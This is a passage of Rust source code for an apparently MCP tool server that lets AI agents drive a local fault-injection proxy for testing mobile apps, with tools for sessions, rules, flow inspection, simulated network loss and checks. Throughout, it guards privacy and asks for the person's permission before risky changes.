        // Ending only waits for what a phone on a bad line had begun, and is refused if that never comes. Switching off closes it.
        let line = self.mine().lines.remove(name).filter(|_| made.is_some());
        if let Some(id) = line {
            let _ = self.client.read("DELETE", &format!("/v1/sessions/{name}/network?id={id}"), None).await; // if that fails, ending says why
        }
        let query = crate::client::query(&[
            ("har", staged.is_some().then(|| "1".into())),
            ("share", (p.har_share == Some(true)).then(|| "1".into())),
            ("run_id", p.run_id.clone()),
            ("if_safe", safe),
            ("instance", made.clone()),
        ]);
        let mut v = match self.client.read("DELETE", &format!("/v1/sessions/{name}?{query}"), None).await {
            Ok((200, v)) => v,
            Ok((409, v)) if v["detail"] == crate::sessions::ENDED => {
                let run = p.run_id.as_ref().map(|id| format!(" --run-id {}", crate::flows::for_shell(id))).unwrap_or_default();
                return Ok(self.guarded(CallToolResult::structured_error(v), "ended", name, &format!("zesty-fault-proxy session end {name}{run}")).await);
            }
            Ok((status, v)) => {
                // Not ended, for a reason of its own (a run to name, for example): it is still this agent's.
                if let Some(made) = made.filter(|_| status != 404 && !v["detail"].as_str().is_some_and(|d| d.contains("isn't that one any more"))) {
                    self.mine().sessions.insert(name.into(), made);
                }
                return Ok(CallToolResult::structured_error(v));
            }
            Err(e) => return Err(McpError::internal_error(format!("{e:#} (the session may or may not have ended)"), None)),
        };
        // Ended: this connection falls back to default now, whatever happens next.
        if let Ok(mut s) = self.session.lock()
            && *s == p.name
        {
            *s = crate::sessions::DEFAULT.into();
        }
        let har = v.as_object_mut().and_then(|o| o.shift_remove("har"));
        if !crate::client::is_end_summary(&v, &p.name) {
            // The reply is not echoed: a malformed one can hold evidence (a partial HAR).
            return Ok(CallToolResult::structured_error(json!({"detail": format!("the daemon's reply is not the summary of session {}; the outcome is unknown (it may have ended)", p.name)})));
        }
        let mut out = crate::client::summary_fields(&v);
        if p.run_id.is_some() {
            out["run"] = v["run"].take();
        }
        if let (Some(path), Some(staged)) = (&p.har_path, staged)
            && let Err(e) = staged.publish_har(har.as_ref(), p.har_share == Some(true))
        {
            // The summary is kept; only the file is missing.
            out["detail"] = json!(format!("{path}: {e}"));
            return Ok(CallToolResult::structured_error(out));
        }
        Ok(CallToolResult::structured(out))
    }

    #[tool(description = "Saved runs, newest first: id, label, verdict and time of each.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn runs_list(&self, Parameters(p): Parameters<RunsQuery>) -> Result<CallToolResult, McpError> {
        self.cut("/v1/runs", "runs", |runs| drop(runs.drain(p.limit.unwrap_or(20).min(runs.len())..)), "left_out").await
    }

    #[tool(description = "One saved run: its label and verdict, rules with hits, and checks. Its flows only on request; hosts and paths in them are aliases.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn run_get(&self, Parameters(p): Parameters<RunGet>) -> Result<CallToolResult, McpError> {
        if !crate::runs::valid_id(&p.id) {
            return Err(McpError::invalid_params("a run id is 32 hex digits: see runs_list", None));
        }
        // Oldest first, unlike flows_list.
        self.cut(&format!("/v1/runs/{}", p.id), "flows", |flows| drop(flows.drain(..flows.len().saturating_sub(p.flows.unwrap_or(0)))), "flows_left_out").await
    }

    #[tool(description = "The devices this daemon knows, and what their traffic has shown: whether requests from each were read, or its app refused the certificate. Their own names stay out. Changes nothing.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn devices_list(&self) -> Result<CallToolResult, McpError> {
        let mut result = self.api("GET", "/v1/devices", None).await?;
        // A phone is often named after its owner, and what an agent reads leaves this machine.
        if let Some(v) = &mut result.structured_content
            && let Some(devices) = v.get_mut("devices").and_then(Value::as_array_mut)
        {
            for d in devices.iter_mut().filter_map(Value::as_object_mut) {
                d.shift_remove("names");
                if d.get("kind").is_some_and(|k| k == "port") {
                    d.shift_remove("ca_placed"); // nobody knows that: `decrypted` shows whether it trusts the CA
                    d.insert("is".into(), json!("whatever uses this proxy port: a program on this computer, or a device pointed at it. No phone that zesty-fault-proxy knows by name"));
                }
            }
            return Ok(CallToolResult::structured(v.take()));
        }
        Ok(result)
    }

    #[tool(description = "Checks on this machine (daemon, CA, the Mac's proxy and firewall, devices' proxy settings, WireGuard), each with a fix. First thing to do when a device gets no traffic or every request fails.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn doctor(&self) -> Result<CallToolResult, McpError> {
        let binary = std::env::current_exe().unwrap_or_default();
        let checks = crate::doctor::run(&crate::client::config_dir(), Ok(&self.client), &binary).await;
        Ok(CallToolResult::structured(crate::doctor::as_json(checks)))
    }

    #[tool(description = "Show the person this session in zesty Studio, the app beside you: one flow, or a search. For what they should look at themselves, not for each step.", annotations(open_world_hint = false))]
    async fn show(&self, Parameters(p): Parameters<ShowPerson>) -> Result<CallToolResult, McpError> {
        self.api("POST", "/v1/show", Some(json!(crate::show::Show { session: self.current(), flow: p.flow, search: p.search }).to_string())).await
    }

    #[tool(description = "One flow by id, with a cURL command for its method and path (the query, headers and body are never kept, so add what the API needs).", annotations(read_only_hint = true, open_world_hint = false))]
    async fn flow_get(&self, Parameters(p): Parameters<FlowGet>) -> Result<CallToolResult, McpError> {
        let path = format!("{}/flows/{}", self.s(), p.flow);
        let mut result = self.api("GET", &path, None).await?;
        if p.include_body == Some(true) && result.is_error != Some(true)
            && let Some(flow) = &mut result.structured_content
        {
            match self.client.read("GET", &format!("{path}/body"), None).await {
                Ok((200, c)) if self.may(ANSWERS).await? => flow["answer"] = json!({"status": c["status"], "body": c["body"], "redacted": c["redacted"]}),
                Ok((200, c)) => flow["answer"] = json!({"status": c["status"], "fields": shape(&c["body"]), "note": NO_VALUES}),
                Ok((_, why)) => (flow["answer"], flow["no_answer"]) = (Value::Null, why["detail"].clone()),
                Err(e) => return Err(McpError::internal_error(format!("{e:#}"), None)),
            }
            return Ok(CallToolResult::structured(flow.take()));
        }
        Ok(result)
    }

    #[tool(description = "Cut one open WebSocket now, without a word, as when a network is lost: a flow that reads `websocket-open`. The flow comes back as it then reads. Take a `mark` before, and wait_for_flow with `after` and the outcome websocket-open shows whether the app comes back. No rule is used up.", annotations(open_world_hint = false))]
    async fn websocket_cut(&self, Parameters(p): Parameters<FlowId>) -> Result<CallToolResult, McpError> {
        self.api("POST", &format!("{}/flows/{}/cut", self.s(), p.flow), None).await
    }

    #[tool(description = "Make the phone of a session that you made slow, or cut it off for 10 s (`lift`); it ends by itself. The whole phone, over WireGuard only. Arm first. `off` ends an agent's. Without `line`: how it is now. Refused until the person lets agents do that. For one request use `fail`.", annotations(open_world_hint = false))]
    async fn network(&self, Parameters(p): Parameters<Network>) -> Result<CallToolResult, McpError> {
        if self.said(SLOW).await?.is_none() {
            return Ok(restart());
        }
        let (here, path) = (self.current(), format!("{}/network", self.s()));
        let answered = |result: CallToolResult| {
            let known = result.is_error == Some(true) || result.structured_content.as_ref().is_some_and(|v| v["line"].is_string());
            known.then_some(result).ok_or_else(|| unclear("how the phone's line is"))
        };
        let refused = |detail: String| Ok(CallToolResult::structured_error(json!({"detail": detail})));
        let by_hand = |words: &str| format!("`zesty-fault-proxy --session {here} network {words}`");
        let (kind, words) = match p.line {
            None => return answered(self.api("GET", &path, None).await?),
            Some(Line::Off) => {
                // Without a number of its own: whether what is on is an agent's, zesty knows.
                let id = self.mine().lines.get(&here).copied();
                let result = answered(self.api("DELETE", &id.map_or(path.clone(), |id| format!("{path}?id={id}")), None).await?)?;
                if id.is_some_and(|id| result.structured_content.as_ref().is_some_and(|v| v["id"] != id)) {
                    self.mine().lines.remove(&here); // over: what is on now, if anything, is another's
                }
                return Ok(result);
            }
            Some(Line::Slow) => ("slow", format!("slow --for {}", p.for_secs.unwrap_or(AGENT_SECS))),
            Some(Line::Lift) => ("lift", "lift".into()),
        };
        if p.for_secs.is_some() && kind == "lift" {
            return Err(McpError::invalid_params("a lift lasts 10 seconds: leave `for_secs` out", None));
        }
        let Some(made) = self.mine().sessions.get(&here).cloned() else {
            return refused(format!("nothing was changed: session {here} isn't one that you made, and what others use is theirs. Make one for the phone that you test with: session_create with `wireguard_peer`"));
        };
        let query = crate::client::query(&[("if_safe", self.if_safe(false).await?), ("instance", Some(made))]);
        let for_secs = (kind == "slow").then(|| p.for_secs.unwrap_or(AGENT_SECS));
        let mut result = answered(self.api("POST", &format!("{path}?{query}"), Some(json!({"line": kind, "for_secs": for_secs}).to_string())).await?)?;
        let Some(v) = &mut result.structured_content else { return Ok(result) };
        if result.is_error == Some(true) {
            // zesty decides, and what no permission would mend it has refused before these two.
            let said = v["detail"].as_str().unwrap_or_default().to_string();
            let switches: Vec<&str> = [(crate::network::NOT_ALLOWED, SWITCH_SLOW), (crate::network::LEAVE, SWITCH_WRITES)].into_iter().filter(|(why, _)| said.contains(why)).map(|(_, switch)| switch).collect();
            if !switches.is_empty() {
                v["detail"] = json!(format!(
                    "nothing was changed. {said} The whole phone has such a line, and what its other apps send again can arrive twice, such as a payment. That is for the person to decide, who has two ways: to run {} themselves, or to turn on {}. {TELL}",
                    by_hand(&words), switches.join(", and ")
                ));
            }
            return Ok(result);
        }
        self.mine().lines.extend(v["id"].as_u64().map(|id| (here.clone(), id)));
        v["tell_the_person_now"] = json!(crate::network::HEED.join(" "));
        if kind == "lift" {
            v["in_flows"] = json!(crate::network::LIFT_IN_FLOWS);
        }
        Ok(result)
    }

    #[tool(description = "Keep this session's JSON answers from now on (sensitive keys masked, the last 50), or stop and drop them. Turning it on returns a `turn`: give it back when you turn it off, so that it stays on for others who asked.", annotations(destructive_hint = true, open_world_hint = false))]
    async fn capture_set(&self, Parameters(p): Parameters<CaptureSet>) -> Result<CallToolResult, McpError> {
        if self.old && !p.on && p.turn.is_none() {
            return Ok(restart());
        }
        let mut result = self.api("POST", &format!("{}/capture", self.s()), Some(json!({"on": p.on, "turn": p.turn}).to_string())).await?;
        if !p.on && let Some(v) = result.structured_content.as_mut().filter(|v| v["capture_bodies"] == true) {
            v["note"] = json!("answers are still kept: somebody else asked for it too");
        }
        if p.on && result.is_error != Some(true) && !self.may(ANSWERS).await?
            && let Some(v) = &mut result.structured_content
        {
            v["note"] = json!(format!("`flow_get` with `include_body` shows the names and sizes of the fields: {NO_VALUES}"));
        }
        Ok(result)
    }

    #[tool(description = "One real answer you have seen, edited by hand, for the next request like it: a read still goes to the API and gets your edits, a write is answered here and not sent. `note` says what happens. A browser may repeat a request by itself and use it up. Undo: rule_disarm.", annotations(open_world_hint = false))]
    async fn change_answer(&self, Parameters(p): Parameters<ChangeAnswer>) -> Result<CallToolResult, McpError> {
        if p.arm == Some(false) && let Some(no) = self.no_values("Arm it (without `arm: false`): the reply has the rule without its body.").await? {
            return Ok(no);
        }
        let mut body = json!({"arm": p.arm != Some(false)});
        if let Some(b) = p.body {
            body["body"] = b;
        }
        if let Some(s) = p.status {
            body["status"] = json!(s);
        }
        if let Some(id) = p.id {
            body["id"] = json!(id);
        }
        if self.older_lets_go().await? {
            return Ok(restart());
        }
        let safe = self.if_safe(false).await?;
        let mut result = self.api("POST", &format!("{}/flows/{}/change?{}", self.s(), p.flow, crate::client::query(&[("if_safe", safe)])), Some(body.to_string())).await?;
        // It would take the place of a rule that holds a write back, or go ahead of it.
        if let Some(rule) = result.structured_content.as_mut().filter(|v| v["detail"] == crate::engine::UNDONE).and_then(|v| v["rule"].as_str().map(str::to_string)) {
            result = self.guarded(result, "changed", &self.current(), &format!("zesty-fault-proxy --session {} disarm {rule} --anyway", self.current())).await;
            if let Some(v) = &mut result.structured_content {
                v["detail"] = json!(format!("{} It is rule {rule} that holds it back: if you armed that one yourself, undo it with rule_disarm first", v["detail"].as_str().unwrap_or_default()));
            }
            return Ok(result);
        }
        if result.is_error != Some(true) && p.arm != Some(false)
            && let Some(v) = &mut result.structured_content
        {
            self.armed(&v["id"], &v["arm"]);
            // The rule holds the body the agent just sent.
            v["armed"] = rule_summary(&v["rule"].take());
            v.as_object_mut().map(|o| o.shift_remove("rule"));
            v["session"] = json!(self.current());
            return Ok(CallToolResult::structured(v.take()));
        }
        Ok(result)
    }

    #[tool(description = "Write this session's requests to a new local HAR 1.2 file: no header values, and only bodies that were kept, masked. Returns the path and the number of entries.", annotations(read_only_hint = false, destructive_hint = false, open_world_hint = false))]
    async fn har_export(&self, Parameters(p): Parameters<HarExport>) -> Result<CallToolResult, McpError> {
        if p.share != Some(true) && let Some(no) = self.no_values("With `share: true` it is written without bodies.").await? {
            return Ok(no);
        }
        let staged = stage_new(&p.path)?;
        let share = if p.share == Some(true) { "?share=1" } else { "" };
        let har = self.client.ok("GET", &format!("{}/har{share}", self.s()), None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        let entries = staged.publish_har(Some(&har), p.share == Some(true)).map_err(|why| McpError::internal_error(format!("{} was not written: {why}", p.path), None))?;
        Ok(CallToolResult::structured(json!({"path": p.path, "entries": entries})))
    }

    #[tool(description = "A kept answer (see capture_set) as a rule that always gives it, for rule_arm: to freeze an answer, not to change one.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn fixture_from_flow(&self, Parameters(p): Parameters<FlowId>) -> Result<CallToolResult, McpError> {
        if let Some(no) = self.no_values("`rewrite_response` changes a real answer, and `mock_response` makes one up.").await? {
            return Ok(no);
        }
        // A real path may hold `{x}` or `*`, which mean something in a rule's `path`.
        let matcher = |c: &Value| match c["path"].as_str().and_then(|p| crate::change::literal(p, |_| false)) {
            Some(regex) => json!({"host": c["host"], "method": c["method"], "path_regex": regex}),
            None => json!({"host": c["host"], "method": c["method"], "path": c["path"]}),
        };
        match self.client.read("GET", &format!("{}/flows/{}/body", self.s(), p.flow), None).await {
            Ok((200, c)) if c.get("body").is_none() => Err(unclear("the kept answer")),
            Ok((200, c)) => Ok(CallToolResult::structured(json!({
                "rule": {"match": matcher(&c), "respond": {"status": c["status"], "body": c["body"]}},
                "redacted": known(&c, "redacted", "what was hidden in it")?,
            }))),
            Ok((_, v)) => Ok(CallToolResult::structured_error(v)),
            Err(e) => Err(McpError::internal_error(format!("{e:#}"), None)),
        }
    }

    #[tool(description = "Start here: what is going on. The sessions with what each reads and lets through, the devices and which session each is in, what is armed in yours, its newest requests, its counts and checks. `not_known`: what couldn't be asked.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn status(&self) -> Result<CallToolResult, McpError> {
        let health = self.client.ok("GET", "/v1/health", None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        let summary = self.api("GET", &format!("{}/summary", self.s()), None).await?;
        if summary.is_error == Some(true) {
            return Ok(summary);
        }
        let current = self.current();
        let mut out = json!({"version": health["version"], "proxy": health["proxy"], "session": current});
        // No session is named here but this connection's own: each call that names one keeps it alive.
        let recent = FlowsQuery { all: None, limit: Some(5), host: None, outcome: None, path: None, method: None, status: None, rule: None, since: None };
        let (sessions, devices, rules, flows) = tokio::join!(self.session_list(), self.devices_list(), self.rule_list(), self.flows_list(Parameters(recent)));
        let mut unknown = Map::new();
        for (name, got) in [("sessions", sessions), ("devices", devices), ("rules", rules), ("flows", flows)] {
            // An empty list only where there is none.
            let why = match got {
                Ok(r) if r.is_error != Some(true) => match r.structured_content {
                    Some(mut v) if v[name].is_array() => {
                        for key in [name, "if_all_undone", "waiting"] {
                            if let Some(found) = v.get_mut(key).filter(|f| !f.is_null()) {
                                out[key] = found.take();
                            }
                        }
                        continue;
                    }
                    _ => "it answered something else than a list".into(),
                },
                Ok(r) => r.structured_content.and_then(|v| v["detail"].as_str().map(str::to_string)).unwrap_or_default(),
                Err(e) => e.message.to_string(),
            };
            unknown.insert(name.into(), json!(why));
        }
        if let Some(all) = out["sessions"].as_array_mut() {
            let unread = all.iter().find(|s| s["name"] == current).and_then(|s| s["unread"].as_u64()).filter(|n| *n > 0);
            let left = short_list(all, &current);
            if let Some(left) = left {
                out["sessions_left_out"] = json!(left);
            }
            if let Some(unread) = unread {
                out["unread"] = json!(format!("{unread} connections since this session began passed by unread or were refused: flows_list with `all`"));
            }
        }
        out["summary"] = summary.structured_content.unwrap_or_default();
        out["agents_may_let_writes_through"] = json!(health[WRITES].as_bool());
        out["agents_may_read_answers"] = json!(health[ANSWERS].as_bool());
        if let Some(may) = health[SLOW].as_bool() {
            out["agents_may_slow_phones"] = json!(may); // left out by a zesty that knows no bad line
        }
        if !health[WRITES].is_boolean() || !health[ANSWERS].is_boolean() {
            unknown.insert("agents".into(), json!("This zesty didn't say whether agents may let writes through or read whole answers. One before 0.6 has no switch for it, and tools for agents of that age ask nobody. This server does neither"));
        }
        if !unknown.is_empty() {
            out["not_known"] = Value::Object(unknown);
        }
        other_version(&health).into_iter().for_each(|o| warn(&mut out, o));
        Ok(CallToolResult::structured(out))
    }

    #[tool(description = "Check a rules document without arming it. With mistakes, or an empty document, the reply shows the whole format.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn rules_lint(&self, Parameters(p): Parameters<Document>) -> Result<CallToolResult, McpError> {
        if p.document.trim().is_empty() {
            return Ok(CallToolResult::structured(json!({"format": FORMAT})));
        }
        let mut result = self.api("POST", "/v1/lint", Some(p.document)).await?;
        if let Some(v) = result.structured_content.as_mut().filter(|v| v["valid"] == false) {
            v["format"] = json!(FORMAT);
        }
        Ok(result)
    }

    #[tool(description = "Arm one rule by hand (its format: `rules_lint` with an empty document). Returns its id and a summary without header values or bodies.", annotations(open_world_hint = false))]
    async fn rule_arm(&self, Parameters(p): Parameters<ArmRule>) -> Result<CallToolResult, McpError> {
        match p.rule {
            Value::Object(m) => self.arm(m, p.position).await,
            _ => Err(McpError::invalid_params("rule must be a JSON object", None)),
        }
    }

    #[tool(description = "The armed rules in the order they are tried: what each still does in a sentence (`says`), who armed it (`by`), how often it matched and fired. `if_undone`: a write may be real then.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn rule_list(&self) -> Result<CallToolResult, McpError> {
        // From the session's own reply: `/rules` also holds each rule, whose fixtures don't belong in an agent's context.
        let mut result = self.api("GET", &self.s(), None).await?;
        if result.is_error != Some(true) && let Some(v) = &mut result.structured_content {
            let all = v["if_all_undone"].take();
            *v = json!({"rules": known(v, "rules", "which rules are armed")?});
            if !all.is_null() {
                v["if_all_undone"] = all;
            }
            v["rules"].as_array_mut().into_iter().flatten().filter_map(Value::as_object_mut).for_each(|r| r.retain(|k, v| k != "real_after" && !v.is_null()));
        }
        Ok(result)
    }

    #[tool(description = "Undo one rule by its id and `arm`, or take back the checks of a name: only what an agent made. Refused where a write could reach the real API then, unless the person lets agents do that.", annotations(idempotent_hint = true, open_world_hint = false))]
    async fn rule_disarm(&self, Parameters(p): Parameters<Undo>) -> Result<CallToolResult, McpError> {
        let mut command = String::new();
        let rule = p.id.is_some();
        let path = match (p.id, p.check) {
            (Some(id), None) if crate::rules::valid_id(&id) => {
                let key = (self.current(), id.clone());
                let own = self.mine().rules.get(&key).copied().filter(|n| p.arm.is_none_or(|a| a == *n));
                // Its own, and only that arming: no question, and no second try by the id alone, which may be somebody else's by now.
                if let Some(n) = own {
                    let mut gone = self.api("DELETE", &format!("{}/rules/{id}?arm={n}", self.s()), None).await?;
                    if gone.is_error == Some(true) && let Some(v) = &mut gone.structured_content {
                        v["detail"] = json!(format!("{}. Nothing was undone: rule_list has what is there now, each with its `arm`", v["detail"].as_str().unwrap_or_default()));
                    } else {
                        self.mine().rules.remove(&key);
                    }
                    return told_what_gets_out(gone);
                }
                if self.old {
                    return Ok(restart());
                }
                command = format!("zesty-fault-proxy --session {} disarm {id} --anyway", self.current());
                let safe = self.if_safe(true).await?;
                format!("rules/{id}?{}", crate::client::query(&[("arm", p.arm.map(|n| n.to_string())), ("if_safe", safe)]))
            }
            (Some(id), None) => return Err(McpError::invalid_params(format!("no armed rule has the id {id:?}"), None)),
            (None, Some(_)) if self.old => return Ok(restart()),
            (None, Some(name)) => format!("expect?{}", crate::client::query(&[("name", Some(name))])),
            _ => return Err(McpError::invalid_params("give either a rule's `id` or a `check`'s name", None)),
        };
        let mut result = self.api("DELETE", &format!("{}/{path}", self.s()), None).await?;
        if rule {
            result = told_what_gets_out(result)?;
        }
        Ok(self.guarded(result, "undone", &self.current(), &command).await)
    }

    #[tool(description = "Undo every rule that agents armed in the session, other agents' too: for your own, `rule_disarm` each. `stay`: a person's. Checks stay, unless `checks`. Refused where a write could reach the real API then, unless the person lets agents do that.", annotations(destructive_hint = true, idempotent_hint = true, open_world_hint = false))]
    async fn rule_disarm_all(&self, Parameters(p): Parameters<UndoAll>) -> Result<CallToolResult, McpError> {
        if self.old || self.older_lets_go().await? {
            return Ok(restart());
        }
        let safe = self.if_safe(false).await?;
        let result = told_what_gets_out(self.api("DELETE", &format!("{}/rules?{}", self.s(), crate::client::query(&[("if_safe", safe), ("checks", (p.checks == Some(true)).then(|| "1".into()))])), None).await?)?;
        // Never `--all`: that takes the person's own rules too, and one of those may hold a payment back.
        let ids: Vec<&str> = result.structured_content.iter().flat_map(|v| v["rules"].as_array()).flatten().filter_map(Value::as_str).collect();
        let commands = ids.iter().map(|id| format!("zesty-fault-proxy --session {} disarm {id} --anyway", self.current())).collect::<Vec<_>>().join("` and `");
        let result = self.guarded(result, "undone", &self.current(), &commands).await;
        if result.is_error != Some(true) {
            let here = self.current();
            self.mine().rules.retain(|(session, _), _| *session != here);
        }
        Ok(result)
    }

    #[tool(description = "Arm every rule and check in a rules document.", annotations(open_world_hint = false))]
    async fn scenario_arm(&self, Parameters(p): Parameters<Document>) -> Result<CallToolResult, McpError> {
        let mut result = self.api("POST", &format!("{}/scenarios", self.s()), Some(p.document)).await?;
        if result.is_error != Some(true)
            && let Some(v) = &mut result.structured_content
        {
            for (id, arm) in v["armed"].as_array().into_iter().flatten().zip(v["arms"].as_array().into_iter().flatten()) {
                self.armed(id, arm);
            }
            v["session"] = json!(self.current());
            return Ok(CallToolResult::structured(v.take()));
        }
        Ok(result)
    }

    #[tool(description = "Clear recorded flows and counters of a session that an agent made; keep the rules. In any other: `flow_mark`.", annotations(idempotent_hint = true, open_world_hint = false))]
    async fn session_reset(&self) -> Result<CallToolResult, McpError> {
        if self.old {
            return Ok(restart());
        }
        self.api("POST", &format!("{}/reset", self.s()), None).await
    }

    #[tool(description = "The session's requests, newest first: method, path, status, outcome, rule. `waiting`: those without an answer yet, and the rule that may hold them. Never bodies or header values.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn flows_list(&self, Parameters(p): Parameters<FlowsQuery>) -> Result<CallToolResult, McpError> {
        // Only a request that was read has a path.
        let read = p.all != Some(true) && p.path.is_none() && p.outcome.is_none();
        let q = crate::client::query(&[
            ("limit", Some(p.limit.unwrap_or(20).min(1000).to_string())),
            ("host", p.host),
            ("outcome", p.outcome),
            ("path", if read { Some("/**".into()) } else { p.path }),
            ("method", p.method),
            ("status", p.status.map(|s| s.to_string())),
            ("rule", p.rule),
            ("since", p.since.map(|s| s.to_string())),
        ]);
        let mut result = self.api("GET", &format!("{}/flows?{q}", self.s()), None).await?;
        let Some(v) = result.structured_content.as_mut().filter(|_| result.is_error != Some(true)) else { return Ok(result) };
        let none = known(v, "flows", "which requests there were")?.is_empty();
        for flow in v["flows"].as_array_mut().into_iter().flatten().filter_map(Value::as_object_mut) {
            flow.retain(|_, v| !v.is_null());
        }
        if read && none {
            let other = self.client.ok("GET", &format!("{}/flows?limit=1000", self.s()), None).await.map_err(|e| McpError::internal_error(format!("whether a request passed by unread isn't known, so an empty list says nothing: {e:#}"), None))?;
            let unread = known(&other, "flows", "whether any request passed by unread")?.iter().filter(|f| f["path"].is_null()).count();
            if unread > 0 {
                v["unread"] = json!(format!("{unread} connections passed by unread or were refused: see them with `all`"));
            }
        }
        Ok(result)
    }

    #[tool(description = "Block until requests like this were answered: by the rule you armed (proof that your fault was served), or as the retry that got through. Gives their rows, or in the end what came instead. Counts from the last arm or reset. Do it before you say that the screen shows a fault, then look at the screen: it may lag. **With `match` it returns as soon as such a request arrives,** answered or not.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn wait_for_flow(&self, Parameters(p): Parameters<WaitForFlow>) -> Result<CallToolResult, McpError> {
        let (count, timeout_ms) = (p.count.unwrap_or(1), p.timeout_ms.unwrap_or(10_000).min(120_000));
        if let Some(matcher) = p.matcher {
            if p.rule.is_some() || p.host.is_some() || p.status.is_some() || p.outcome.is_some() || p.path.is_some() || p.method.is_some() || p.since.is_some() || p.after.is_some() {
                return Err(McpError::invalid_params("`match` takes only `count` and `timeout_ms` beside it: host, method and path go inside it, and an arrival has no rule, status or outcome yet", None));
            }
            let body = json!({"match": matcher, "count": count, "timeout_ms": timeout_ms});
            let came = self.api("POST", &format!("{}/wait", self.s()), Some(body.to_string())).await?;
            return if came.is_error == Some(true) || came.structured_content.as_ref().is_some_and(|v| v["matched"].is_u64()) { Ok(came) } else { Err(unclear("whether they came")) };
        }
        let q = crate::client::query(&[
            ("host", p.host),
            ("since", p.since.map(|s| s.to_string())),
            ("after", p.after.map(|s| s.to_string())),
            ("rule", p.rule),
            ("status", p.status.map(|s| s.to_string())),
            ("outcome", p.outcome),
            ("path", p.path),
            ("method", p.method),
            ("count", Some(count.to_string())),
            ("timeout_ms", Some(timeout_ms.to_string())),
        ]);
        let mut result = self.api("POST", &format!("{}/flows/wait?{q}", self.s()), None).await?;
        if result.is_error != Some(true) {
            known(result.structured_content.as_ref().unwrap_or(&Value::Null), "flows", "whether they came")?;
        }
        // The rows themselves, short: an id alone costs a second call.
        if let Some(v) = &mut result.structured_content
            && let Some(Value::Array(mut rows)) = v.as_object_mut().and_then(|o| o.shift_remove("rows"))
        {
            rows.iter_mut().filter_map(Value::as_object_mut).for_each(|r| r.retain(|k, v| !v.is_null() && !matches!(k.as_str(), "host" | "at_ms")));
            v["flows"] = Value::Array(rows);
        }
        Ok(result)
    }

    #[tool(description = "The present moment: take it right before a tap or a retry, then wait_for_flow with `after` counts only what started later.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn flow_mark(&self) -> Result<CallToolResult, McpError> {
        self.api("POST", &format!("{}/mark", self.s()), None).await
    }

    #[tool(description = "Which rule would handle a request, and why the others don't. For a flow already seen, by the rules armed now; or for any request, by a document. Sends, arms and counts nothing.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn rules_explain(&self, Parameters(p): Parameters<RulesExplain>) -> Result<CallToolResult, McpError> {
        let (document, method, url) = match (p.flow, p.document, p.method, p.url) {
            (Some(flow), None, None, None) if p.headers.is_none() && p.body.is_none() => return self.api("GET", &format!("{}/flows/{flow}/explain", self.s()), None).await,
            (None, Some(document), Some(method), Some(url)) => (document, method, url),
            _ => return Err(McpError::invalid_params("give either `flow` alone, for the rules armed now (make the app send the request once, then take its id from flows_list), or all of `document`, `method` and `url`", None)),
        };
        let doc = crate::rules::parse(&document).map_err(|e| McpError::invalid_params(e.to_string(), None))?;
        let out = crate::engine::explain_request(&doc, &method, &url, &p.headers.unwrap_or_default(), p.body.as_deref()).map_err(|e| McpError::invalid_params(e, None))?;
        Ok(CallToolResult::structured(out))
    }

    #[tool(description = "Add checks (a document's `expect`), for `verify`. They count from now on.", annotations(open_world_hint = false))]
    async fn expect_add(&self, Parameters(p): Parameters<Expectations>) -> Result<CallToolResult, McpError> {
        let mut result = self.api("POST", &format!("{}/expect", self.s()), Some(p.expectations.to_string())).await?;
        // Before anything has happened, a check has neither passed nor failed: `verify` says.
        if let Some(v) = result.structured_content.as_mut().filter(|v| v["expectations"].is_array()) {
            v["expectations"].as_array_mut().into_iter().flatten().filter_map(Value::as_object_mut).for_each(|e| drop(e.shift_remove("passed")));
            return Ok(CallToolResult::structured(v.take()));
        }
        Ok(result)
    }

    #[tool(description = "Look at every check now. `passed` is null without any. With `requests` 0 nothing came that a check could count, so a check for none proves nothing. `unchecked` names what no check sees, or that the phone's line was bad on purpose meanwhile: tell the person.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn verify(&self) -> Result<CallToolResult, McpError> {
        let mut result = self.api("POST", &format!("{}/verify", self.s()), None).await?;
        if result.is_error != Some(true)
            && let Some(v) = &mut result.structured_content
            && known(v, "expectations", "what was checked")?.is_empty()
        {
            v["passed"] = Value::Null; // a 0.3.0 daemon calls it a pass
        }
        Ok(result)
    }

    #[tool(description = "The CA certificate's SHA-256 fingerprint, to compare with what a device shows. The certificate itself: http://fault-proxy.test/ through the proxy.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn ca_info(&self) -> Result<CallToolResult, McpError> {
        let mut result = self.api("GET", "/v1/ca", None).await?;
        result.structured_content.iter_mut().filter_map(Value::as_object_mut).for_each(|ca| ca.retain(|k, _| k == "sha256"));
        Ok(result)
    }

    #[tool(description = "Make one request fail or be slow: an error, slow, no-connection, payment (402), login (401 for everything), empty-list, or cut (a WebSocket, `seconds` after it opens). The answer's `note` says what will happen and how long it holds: tell the person that. A read or a cut by its path fails once; a write, a cut connection or a whole host until rule_disarm. Then wait_for_flow with its id as `rule`, and its `outcome`.", annotations(open_world_hint = false))]
    async fn fail(&self, Parameters(ask): Parameters<crate::fail::Ask>) -> Result<CallToolResult, McpError> {
        let mut result = self.api("POST", &format!("{}/fail", self.s()), Some(json!(ask).to_string())).await?;
        if result.is_error != Some(true)
            && let Some(v) = &mut result.structured_content
        {
            v["session"] = json!(self.current());
            if ask.arm {
                has_id(v)?;
                self.armed(&v["id"], &v["arm"]);
                v["armed"] = rule_summary(&v["rule"].take());
                v.as_object_mut().map(|o| o.shift_remove("rule"));
            }
        }
        Ok(result)
    }

    #[tool(description = "Fail a share of the requests at random, the same ones again with the same seed: a status, or a connection fault.", annotations(open_world_hint = false))]
    async fn fault_flaky(&self, Parameters(p): Parameters<FaultFlaky>) -> Result<CallToolResult, McpError> {
        let mut rule = base_rule(&p.target);
        if p.kind.is_some() && p.status.is_some() {
            return Err(McpError::invalid_params("give either `status` or `kind`", None));
        }
        match p.kind {
            Some(kind) => rule.insert("fail".into(), json!({"kind": kind})),
